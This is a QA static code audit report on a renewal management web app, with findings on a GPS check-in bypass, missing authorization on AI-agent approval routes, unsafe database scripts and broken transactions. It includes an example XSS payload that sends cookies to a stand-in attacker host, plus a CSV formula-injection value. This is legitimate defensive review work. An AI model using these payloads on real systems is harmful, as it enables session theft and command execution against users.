# QA Test Report — Renewal Management Tool (RMT)

**Prepared by:** QA Engineering (Static Code Audit)
**Date:** 2026-09-17
**Type:** Full-codebase static/sandbox QA review (read-only; no code modified)
**Scope:** Backend (Express/PostgreSQL), AI Agent subsystem (Gemini), Frontend (React/Vite), DB/Config/Infra/Repo hygiene
**Method:** Line-by-line manual review across ~29,000+ LOC in application code, cross-checked against test coverage, docs, and deployment config.

---

## 1. Executive Summary

The application is generally well-engineered with visible evidence of prior security hardening (documented "SECURITY:" fix comments, RBAC scoping helpers used consistently in most routes, parameterized SQL throughout, a genuinely thoughtful multi-layer safety-gate design around the AI agent). However, this review found **1 Critical business-logic integrity bypass**, **1 Critical data-corruption risk**, and **multiple High-severity authorization gaps**, concentrated almost entirely in the newer/less-tested surfaces: the field-visit GPS verification feature and the AI Agent approval-inbox routes (`server/routes/agent.js`).

| Severity | Count |
|---|---|
| Critical | 3 |
| High | 6 |
| Medium | 10 |
| Low | 9 |

**Top 3 issues requiring immediate attention:**
1. Field-visit GPS geofence check-in can be trivially spoofed by the user it's meant to verify (Visits.jsx).
2. `server/routes/agent.js` has no role/ownership checks — any authenticated user can view and approve/reject AI-drafted actions across every department (cross-tenant IDOR).
3. `npm run db:clear` / `npm run db:keep100` unconditionally wipe/truncate the live `renewals` table with no environment guard, confirmation, or backup step.

---

## 2. Critical Findings

### C-1. Field-visit GPS check-in is trivially bypassable by the user it verifies
**File:** `src/pages/Visits.jsx` (lines 238–248, 259–264, 341–414, 866–884)

The check-in flow exists to verify a field rep is physically at a client's location (Haversine distance ≤100m, GPS accuracy ≤50m). Two mechanisms defeat this entirely:
- If the device's GPS doesn't respond within 4 seconds, `fallbackToClientCoords()` auto-fires, silently setting the user's coordinates to the **client's own stored coordinates** with a fabricated accuracy value — satisfying every check-in gate automatically.
- A permanently visible "📍 Use Mock Geolocation (Demo Fallback)" button lets the user do this on demand at any time, with no environment flag hiding it in production.

**Failure scenario:** A field rep denies/disables GPS (or is simply indoors, where GPS is often weak), waits 4 seconds or taps the mock-location button, and produces a "verified" client check-in from anywhere — home, another city, etc. This defeats the entire purpose of the visit-verification feature.
**Recommendation:** Remove the auto-fallback and demo button from production builds; gate any demo/mock geolocation behind a build-time flag or backend-verified demo-mode check; consider server-side validation using device sensor fusion or requiring an accuracy threshold to hard-fail rather than fall back.

### C-2. Destructive database scripts have no safeguards and are wired into `npm` scripts
**Files:** `clear-records.js`, `keep100Records.js` (root), invoked via `npm run db:clear` / `npm run db:keep100`

Both scripts connect through the app's own DB pool (defaulting to the same `PGHOST`/`PGDATABASE` the live app uses) and unconditionally `DELETE FROM renewals` or truncate to 100 rows. There is no `NODE_ENV` check, no confirmation prompt/flag, no dry-run mode, and no backup step.

**Failure scenario:** Anyone (a developer, a CI job, or an agent with repo/shell access) running `npm run db:clear` against a `.env` accidentally pointed at production irreversibly deletes all renewal/client data in one command.
**Recommendation:** Add an explicit `--yes`/confirmation flag, a `NODE_ENV !== 'production'` guard, and/or require the script to print the resolved DB host and require interactive confirmation before proceeding.

### C-3. Broken/no-op database transactions in user deletion routes
**File:** `server/routes/adminUsers.js` (lines 227–254, `DELETE /:id`; lines 302–330, `DELETE /:id/permanent`)

Both handlers call `db.query('BEGIN')` followed by several more `db.query(...)` statements and then `COMMIT`/`ROLLBACK` — but `db` is the raw `pg.Pool`, not a checked-out client. Each `pool.query()` call independently acquires and releases its own connection from the pool, so `BEGIN` executes on one connection and is returned to the pool before the next statement runs (likely on a different connection). The statements are **not actually wrapped in a transaction** — each auto-commits individually — and `ROLLBACK` on error is a no-op since no transaction is active on whatever connection it lands on.

For contrast, `server/routes/renewals.js` (lines 556, 633, 1322) does this correctly via `const client = await db.connect(); client.query('BEGIN'); ...; client.release();`.

**Failure scenario:** If one of the FK-nulling UPDATE statements in a user-deletion sequence fails after earlier statements already succeeded (e.g., a transient DB error), the earlier writes are permanently committed with no real rollback — leaving the database in a partially-deleted, inconsistent state (e.g., a user's renewals nulled out but the user row itself not deleted).
**Recommendation:** Rewrite both routes to use `db.connect()` for a dedicated client, run BEGIN/COMMIT/ROLLBACK and all statements on that client, and release it in a `finally` block, matching the existing correct pattern in `renewals.js`.

---

## 3. High-Severity Findings

### H-1. AI Agent approval-inbox routes have no authorization/RBAC scoping (cross-tenant IDOR)
**File:** `server/routes/agent.js`

- `GET /episodes` (lines 59–75): returns **all** pending AI-drafted actions (`agent_episodes`) across every department/client to any authenticated user — no role check, no scope filter (`buildScopeClause`/`isRecordVisibleToUser`, used consistently elsewhere in the app, is never applied here).
- `POST /episodes/:id/verdict` (lines 78–101): lets any authenticated user approve/reject **any** episode by ID, with no ownership check tying the episode's linked renewal to the caller's department/category scope.
- `POST /daily-sweep` and `GET /guardian-health` (lines 104–123): no role gate at all — any authenticated user can trigger the full daily AI sweep or the Guardian integrity scan on demand.

Note: `AgentDrawer.jsx` (line 313) hides this UI from `user`/`sales` roles in the frontend — but this is a **frontend-only mitigation**. All three routes are directly reachable (e.g., via a raw HTTP request with a valid low-privilege token), so the protection does not actually exist server-side.

**Failure scenario:** A low-privilege "sales"/"user" role account calls `GET /api/agent/episodes` directly and sees draft outreach text, contract values, and client data for every department, not just their own; or calls `POST /api/agent/episodes/<id>/verdict` with a guessed/enumerated ID to approve or reject an AI action on a renewal outside their scope. Repeated calls to `/daily-sweep` by any user can also exhaust the shared daily Gemini API quota for the whole organization.
**Recommendation:** Apply `requireRole`/scope checks matching the pattern already used in `automation.js` and other routes; validate the episode's linked renewal against the caller's visible scope before allowing a verdict update.

### H-2. Approving an AI agent action currently has no downstream effect
**File:** `server/routes/agent.js` (lines 78–101), cross-checked against `server/services/emailService.js` and `server/agent/secondBrain.js`

Setting `human_verdict = 'approved'` only updates a database row — no code path was found anywhere in `server/` that reads an `'approved'` verdict and actually sends the drafted outreach email. `secondBrain.js`'s lesson-extraction logic only reads `'rejected'`/`'edited'` verdicts. This means the entire safety-gate chain (`safetyGate.js`, `riskScorer.js`) currently guards an action that isn't wired to execute — clicking "Approve" appears to succeed but nothing is actually sent to the client.
**Recommendation:** Confirm whether this is intentional (feature incomplete) or a regression; if the approval inbox is meant to be functional, wire the `'approved'` verdict to actually trigger the email send.

### H-3. Stored/reflected XSS via unescaped map popups using database-sourced fields
**File:** `src/pages/Visits.jsx` (lines 1185–1194, 1297, 1319, 1345)

`bindPopup()` (Leaflet) is called with raw template literals interpolating `log.full_name`, `log.role`, `log.ip_address`, `log.city`, `log.region`, `log.country`, `log.isp`, and `details.visit.cst_name` directly into HTML. Leaflet renders `bindPopup` content as live HTML, not escaped text. `city`/`region`/`isp` originate from a geo-IP lookup that can reflect attacker-influenced data for a spoofed IP (see M-2 below); `full_name`/`cst_name` are user-editable profile fields.

**Failure scenario:** A user sets their display name to `<img src=x onerror=fetch('https://evil.example/steal?c='+document.cookie)>`. When an admin opens the "Login Geo" or "Visit Details" map popup for that user, the payload executes in the admin's browser session.
**Recommendation:** Escape all interpolated values before inserting into `bindPopup` HTML, or build popup content via DOM APIs (`textContent`) instead of string concatenation.

### H-4. Public login page exposes full user directory and passwordless "demo login"
**File:** `src/pages/Login.jsx` (lines 67–72, 250–293)

The login page fetches `/api/auth/demo/users` **unauthenticated** and, if data is returned, displays every user's full name, email, and role with a "Quick Demo Login" button that logs in as that user with no password via `/api/auth/demo/login`. There is no frontend indication of environment, and the frontend adds no additional safeguard beyond whatever backend `DEMO_MODE` gate exists.

**Failure scenario:** If `DEMO_MODE` is ever left enabled in a production-facing deployment (misconfiguration, forgotten env var), this is a complete, zero-credential account-takeover primitive for any account, plus a PII leak of every user's name/email to unauthenticated visitors.
**Recommendation:** Verify the backend `DEMO_MODE` flag is hard-disabled in production and cannot be toggled via a client-controlled input; consider removing this UI entirely outside of a dedicated demo build.

### H-5. Client-spoofable IP used for security-relevant geolocation logging
**File:** `server/utils/geoIp.js` (line 78)

The IP used for login-audit geolocation is read directly from the `X-Forwarded-For` header (`req.headers['x-forwarded-for']?.split(',')[0]`) rather than through Express's `trust proxy`-aware `req.ip` (which is otherwise correctly configured in `server/index.js`). A client can set an arbitrary `X-Forwarded-For` value to inject a fake IP/location into `user_login_logs`, polluting the admin-facing login-audit trail. The subsequent geo-IP lookup is also made over plain HTTP, and the raw (attacker-controllable) IP string is interpolated directly into the outbound lookup URL without format validation.
**Recommendation:** Derive the IP from `req.ip` (respecting `trust proxy`) instead of the raw header; validate the value as a well-formed IPv4/IPv6 address before using it in any outbound request.

### H-6. Mixed package managers with drifted lockfiles
**Files:** `package-lock.json`, `pnpm-lock.yaml`, `pnpm-workspace.yaml`

Both an npm lockfile and pnpm lockfile/workspace files are committed simultaneously. The pnpm lockfile is stale relative to the current `package.json` (predates recent dependency changes), while the Dockerfile explicitly uses `npm ci`. A developer or script running `pnpm install` would get a different, out-of-sync dependency tree than what actually ships in the Docker image.
**Recommendation:** Pick one package manager, remove the other's lockfile/workspace file, and document the choice.

---

## 4. Medium-Severity Findings

### M-1. RenewalsList pagination is non-functional
**File:** `src/pages/RenewalsList.jsx` (lines 512–514, 1076, 1133)
`page` state exists and is a fetch-effect dependency, but the actual fetch URL hardcodes `page=1&limit=10000` and never includes `page` in the query string; there is no client-side pagination UI or slicing. The app always fetches up to 10,000 rows in a single request. If a customer's dataset ever exceeds 10,000 renewals, later records are silently dropped with no warning and no way to page to them.

### M-2. Approving an edit request silently clears all active filters
**File:** `src/pages/RenewalsList.jsx`, `handleApproveEdit` (~lines 1179–1196)
On successful approval, the handler calls `setSearch('')` and `setSearchParams({})`, wiping the user's entire active filter/search state — unrelated to the action performed. An admin working a filtered view loses all filters after approving a single edit.

### M-3. CSV export vulnerable to CSV/Excel formula injection
**File:** `src/pages/RenewalsList.jsx`, `handleExportSelected`/`handleExportCSV` (~lines 936–966, 1163–1177)
Exported fields are escaped for commas/quotes but not checked for a leading `=`, `+`, `-`, or `@` — the standard CSV-injection vectors. Since `client_name`/`owner` can originate from CSV import or free-text form fields, a value like `=cmd|'/c calc'!A1` would round-trip into every exported file and could execute as a formula when opened in Excel/Sheets.

### M-4. Naive UTC assumption in date formatting with no fallback
**File:** `src/utils/formatters.js`, `formatDateTime`/`formatTimeAgo` (lines 59–105)
Any timestamp string without an explicit timezone suffix is assumed to be UTC and has `Z` force-appended before parsing, then rendered in `Asia/Kolkata`. If any backend path ever returns a naive local-time string instead, times will silently display shifted by the UTC offset with no error surfaced.

### M-5. `automation_settings` "off" switch fails open on DB error
**File:** `server/agent/safetyGate.js` (lines 107–109, 230–237)
If the database call that checks whether AI automation is toggled off throws an error, the check fails open (treats it as "allowed") rather than blocking. Documented as acceptable for test environments, but if this table becomes unreachable in a real production incident, the "automation switch OFF" veto would silently stop applying (other safety checks still apply, so impact is bounded, but this is a fail-open pattern worth hardening).

### M-6. No timeout on Gemini API calls; stuck jobs can permanently occupy queue capacity
**File:** `server/agent/geminiClient.js` (all exported functions); `server/agent/jobProcessor.js`
No `AbortController`/timeout wraps calls to `generateContent`. A hung network call blocks that step indefinitely. Since `jobProcessor.js` caps concurrency at 2 (`CONCURRENCY_CAP = 2`), two stuck calls would permanently degrade the entire AI job queue for all users.

### M-7. `dailySweep.js` has no overlap/locking guard
**File:** `server/agent/dailySweep.js` (line 9)
`runDailySweep()` can be invoked concurrently (e.g., by any user via the unguarded `/daily-sweep` route in H-1). An idempotency key on episode inserts limits the damage to wasted Gemini API calls rather than duplicate data, but the lack of a lock is still a design gap.

### M-8. Stale/misleading project documentation
**File:** `RMT-Project-Brief.md`
Explicitly framed as an "AI assistant context primer," but multiple claims are verifiably false against the current codebase: claims auth is "Zoho SSO only" with no password login (actual: full RBAC v2 with password login), claims "no test suite exists" (actual: 12 test files), claims "no TypeScript" (actual: `tsconfig.json` present), and cites a specific git commit containing leaked AWS credentials that does not exist in this repository's history. Anyone or any AI trusting this file as ground truth will reason incorrectly about the system.

### M-9. Weak default DB credentials hardcoded as fallbacks
**File:** `server/db.js` (lines 6–10)
`PGUSER`/`PGPASSWORD` fall back to hardcoded values (`marslab_user`/`marslab123`) if the environment variables are unset. Intended for local dev and correctly overridden in Docker Compose, but a production deployment that forgets to set `PGPASSWORD` would silently attempt to connect with a guessable password rather than failing fast.

### M-10. Stale SQLite-era scripts left in repo, inconsistent with current Postgres-only architecture
**Files:** `clear-records.cjs`, `update-db.js`, `update-users.cjs`
These `require('better-sqlite3')` (not even a listed dependency) and reference a role model (`finance`/`sales`/`admin`) that predates the current RBAC v2 roles. They are not wired into any `npm` script and would fail immediately if run, but remain in the repo as confusing dead code.

---

## 5. Low-Severity / Code Quality Findings

| # | Finding | Location |
|---|---|---|
| L-1 | `npm test` glob (`test/**/*.test.js`) silently skips 5 `.mjs` test files in `test/`, so `npm test` can report green without running them. | `package.json` line 21 |
| L-2 | Refresh-token reuse detection revokes only the presented token, not the full token family, on detected reuse (standard theft-mitigation gap). | `server/routes/auth.js` lines 307–316 |
| L-3 | Code comment claims refresh cookie is `SameSite=Strict`; actual value is `lax`. Not exploitable given the cookie's path scope, but comment/code mismatch. | `server/routes/auth.js` lines 91, 97 |
| L-4 | Tile-proxy route forwards `z`/`x`/`yFile` path params upstream with no format validation (fixed host, so not SSRF, but unchecked path forwarding). | `server/routes/tiles.js` lines 8–11 |
| L-5 | Real-looking API keys/secrets (Gemini, JWT, webhook) sit in a plaintext `.env` in a "Demo" project folder; correctly gitignored, but worth rotating given the folder's name/purpose. | `.env` lines 13–14, 20, 25 |
| L-6 | Root-level personal/scratch files committed to the repo (CSV/XLSX exports, walkthrough PDF/HTML, various `test-*.js` scripts with hardcoded local credentials), bloating the repo with non-runtime content. | repo root |
| L-7 | Icon-only buttons largely lack `aria-label`; only 17 instances found across the entire frontend despite many icon-only controls (filter toggles, sidebar toggles, copy buttons). | across `src/` |
| L-8 | `console.log`/`console.warn` debug statements (including emoji-prefixed logs) left in production code paths. | `src/context/AuthContext.jsx`, `src/pages/RenewalsList.jsx`, `src/pages/Visits.jsx` |
| L-9 | `README.md` is a single placeholder line; all real documentation lives in the stale `RMT-Project-Brief.md` (see M-8). | `README.md` |

---

## 6. Positive Findings (Reviewed, No Issues Found)

To keep this report balanced, the following areas were reviewed in depth and found to be **well implemented**:

- **SQL injection:** No string-concatenated SQL found anywhere in `routes/*.js` or the AI agent's query layer. `queryEngine.js` uses a hardcoded allow-list of columns/operators/aggregates with all values bound as parameters; `naturalLanguageEditor.js` independently re-validates any LLM-proposed field name against a fixed allow-list even though the caller already filtered it (genuine defense-in-depth).
- **AI safety gates:** `safetyGate.js`/`riskScorer.js`/`agentRunner.js`'s tool-permission tiers correctly hard-block destructive tools (`delete_renewal_record`, `edit_pricing_structure`) ahead of any role check, with tested loop-detection and a bounded step count (`MAX_STEPS = 12`).
- **LLM output trust model:** Every Gemini output (tool choice, field edits, query specs, draft prose) is independently re-validated by the calling code rather than trusted structurally — a consistently applied and correct pattern.
- **Docker/deployment hardening:** `docker-compose.yml`/`Dockerfile` show clear evidence of a prior hardening pass (non-root user, read-only filesystem, dropped capabilities, no public DB port, pinned patched base image), with comments documenting what was fixed.
- **Secret hygiene:** `.env` is correctly gitignored and confirmed absent from git history — no secret leak into version control.
- **RBAC scoping (general):** Outside of the flagged `agent.js` routes, the large majority of list/detail endpoints (notably `renewals.js`) consistently apply `buildScopeClause`/`isRecordVisibleToUser` and were verified against a real Postgres test suite (`rbacScoping.test.js`).

---

## 7. Test Coverage Assessment

- `test/agentRunner.test.js`, `test/rbacScoping.test.js`, `test/safetyGate.test.js` are genuine, meaningful tests (not superficially mocked) covering the AI agent's tool-permission logic and RBAC scoping against a real database.
- **Gap:** No test exercises `server/routes/agent.js` at the HTTP/route layer — none of the missing-authorization findings (H-1) would be caught by the current suite, since it only tests underlying library functions, never route-level authorization.
- **Gap:** `npm test`'s glob pattern does not execute the 5 `.mjs` test files present in `test/` (L-1) — coverage may be silently lower than it appears from a green `npm test` run.
- No automated frontend tests (unit or e2e) were found; the `scripts/qa-*.mjs` files appear to be manual Puppeteer-driven capture scripts rather than an automated regression suite.

---

## 8. Recommendations Summary (Priority Order)

1. Fix or remove the GPS check-in bypass in `Visits.jsx` (C-1) before this feature is relied upon for any compliance/payroll purpose.
2. Add role/scope checks to all `server/routes/agent.js` endpoints (H-1); decide whether the approval pipeline should actually send emails (H-2) or remove/label it as not-yet-functional.
3. Add a safety guard (env check + confirmation) to `clear-records.js`/`keep100Records.js` (C-2), or remove them from `npm run` scripts entirely.
4. Fix the broken transaction handling in `adminUsers.js` delete routes (C-3) using the correct `db.connect()` pattern already used in `renewals.js`.
5. Escape user/geo-IP-derived data before injecting into Leaflet popups (H-3); sanitize CSV export fields against formula injection (M-3).
6. Resolve the mixed npm/pnpm lockfile situation (H-6) and refresh `RMT-Project-Brief.md` (M-8) so it stops actively misleading future contributors (human or AI).
7. Address the remaining Medium/Low items opportunistically; none are urgent in isolation, but several (M-1 pagination, L-1 test glob) represent silent-failure risks that should be fixed before they cause a production incident that's hard to diagnose.

---

*This report reflects a static/manual code review only. No penetration testing, load testing, or live application testing against a running instance was performed. Line numbers refer to the codebase state as of 2026-09-17 and may drift as the code changes.*
